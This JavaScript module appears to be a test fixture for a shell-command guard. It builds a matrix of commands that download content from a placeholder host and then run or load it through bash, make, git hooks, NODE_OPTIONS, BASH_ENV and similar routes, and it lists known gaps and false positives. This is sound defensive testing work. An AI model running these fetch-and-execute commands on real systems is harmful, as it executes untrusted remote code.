/**
 * #2640 (step 1): the synthetic matrix of the external-change guard. Each row writes content from outside (WRITERS)
 * into a path (PATHS) and then lets it reach a slot where it is run or loaded (SLOTS). Development only: not in the
 * distributed package (package.json "files"). Used by test/test_guard_matrix.mjs and by scripts/guard-replay.mjs
 * (--synthetic). No row is ever run: the commands are only given to the guard.
 */
export const U='https://example.com/x';
// the path forms: a literal absolute directory, one a variable gives, a relative directory and the working directory
export const PATHS={
 literal:{dir:'/tmp/w',pre:''},
 variable:{dir:'"$D"',pre:'D=/tmp/w; '},
 relative:{dir:'sub',pre:''},
 cwd:{dir:'.',pre:''},
};
const at=(d,n)=>d==='.'?n:`${d}/${n}`;
const dot=(d,n)=>d==='.'?`./${n}`:at(d,n);
// the writer forms: a file p from another host, or a directory d filled from it (a clone, an unpacked archive)
export const WRITERS={
 curl:p=>`curl -fsSL ${U} -o ${p}`,
 gh:p=>`gh release download v1 -R o/r -p x -O ${p}`,
 tee:p=>`curl -fsSL ${U} | tee ${p} >/dev/null`,
 redirect:p=>`curl -fsSL ${U} > ${p}`,
 clone:(p,d)=>d==='.'?`git clone ${U}/r.git .`:`git clone ${U}/r.git ${d}`,
 unpack:(p,d)=>d==='.'?`curl -fsSL ${U}/a.tgz | tar xz`:`curl -fsSL ${U}/a.tgz | tar xz -C ${d}`,
};
// the slots: [the file name written, the later command that runs or loads the file p in the directory d]
export const SLOTS={
 execute:['x.sh',p=>`bash ${p}`],
 'execute-direct':['x.sh',(p,d)=>`chmod +x ${dot(d,'x.sh')} && ${dot(d,'x.sh')}`],
 source:['x.sh',(p,d)=>`. ${dot(d,'x.sh')}`],
 'load-awk':['p.awk',p=>`awk -f ${p} data.txt`],
 'load-node':['w.js',(p,d)=>`node -r ${dot(d,'w.js')} app.js`],
 'load-make':['x.mk',p=>`make -f ${p}`],
 build:['Makefile',(p,d)=>d==='.'?'make':`make -C ${d}`],
 'cd-build':['Makefile',(p,d)=>d==='.'?'make':`cd ${d} && make`],
 git:['.git/hooks/pre-commit',(p,d)=>d==='.'?'git commit -m x':`git -C ${d} commit -m x`],
 'git-hookspath':['pre-commit',(p,d)=>`git -c core.hooksPath=${d} commit -m x`],
 'env-node':['w.js',(p,d)=>`NODE_OPTIONS="--require ${dot(d,'w.js')}" node app.js`],
 'env-python':['m.py',(p,d)=>`PYTHONPATH=${d} python3 app.py`],
 'env-bash':['x.sh',p=>`BASH_ENV=${p} bash -c 'echo hi'`],
 'env-git':['g.cfg',p=>`GIT_CONFIG_GLOBAL=${p} git status`],
 'move-cp':['m.txt',p=>`cp ${p} Makefile && make`],
 'move-mv':['m.txt',p=>`mv ${p} Makefile && make`],
 'move-ln':['m.txt',p=>`ln -sf ${p} Makefile && make`],
 'move-tee':['m.txt',p=>`tee Makefile < ${p} >/dev/null && make`],
};
const key=(w,p,s)=>`${w}/${p}/${s}`;
// The rows that do not ask on main, each with the reason. Every other row of the matrix asks on main.
// A clone does not bring the remote's hooks (git does not copy .git/hooks), so git in the cloned directory passes.
export const NOT_REACHED=new Map(['literal','variable','relative','cwd'].map(p=>[key('clone',p,'git'),'a clone does not copy hooks; git commit runs none of its files']));
// The gaps of main (step 1): the content reaches the slot, but main passed. Step 3 (#2640) reads the assignments before
// git (GIT_CONFIG_GLOBAL=f git status): they ask now, as every other row that reaches.
export const GAPS_CLOSED=new Map([
 ...['literal','relative','cwd'].map(p=>[key('gh',p,'env-git'),'gh release download -O: git reads the downloaded file as its config (GIT_CONFIG_GLOBAL)']),
 ...['literal','relative','cwd'].map(p=>[key('clone',p,'env-git'),'git reads a cloned file as its config (GIT_CONFIG_GLOBAL)']),
]);
// The reported false positives (ask on main): they pass once the content is followed to where it reaches (step 3).
export const FALSE_ASKS=[
 {id:'devnull',command:`pgrep -fl "name review-78" | cut -c1-200; make help 2>/dev/null | head -n 30; curl -s -o /dev/null -w '%{http_code}\\n' http://127.0.0.1:8080/; git worktree list | wc -l; df -h /Volumes/v | tail -n 1; docker ps --format '{{.Names}}' | head -n 30`,why:'curl writes to /dev/null: nothing is written that a later command could read'},
 {id:'gh-url-xargs',command:`gh project item-add 8 --owner O --url https://github.com/O/r/issues/95 --format json --jq .id | xargs -I{} gh api graphql --silent -F query=@/tmp/x/board-set.graphql -f item={} -f start=2026-12-28 -f status=a`,why:'gh project item-add writes no file; --url names an Issue, not a clone'},
];
// The halves of the reports: each passes on main alone.
export const CONTROLS=[
 `curl -s -o /dev/null -w '%{http_code}\\n' http://127.0.0.1:8080/`,
 'gh project item-add 8 --owner O --url https://github.com/O/r/issues/95 --format json --jq .id',
 'gh api graphql --silent -F query=@/tmp/x/board-set.graphql -f item=PVTI_x -f start=2026-12-28 -f status=a',
];
/** Every row of the matrix: {writer, path, slot, key, command}. */
export function rows(){
 const out=[];
 for(const [w,write] of Object.entries(WRITERS))for(const [pf,{dir,pre}] of Object.entries(PATHS))for(const [s,[name,consume]] of Object.entries(SLOTS)){
  const p=at(dir,name);
  out.push({writer:w,path:pf,slot:s,key:key(w,pf,s),command:`${pre}${write(p,dir)} && ${consume(p,dir)}`});
 }
 return out;
}
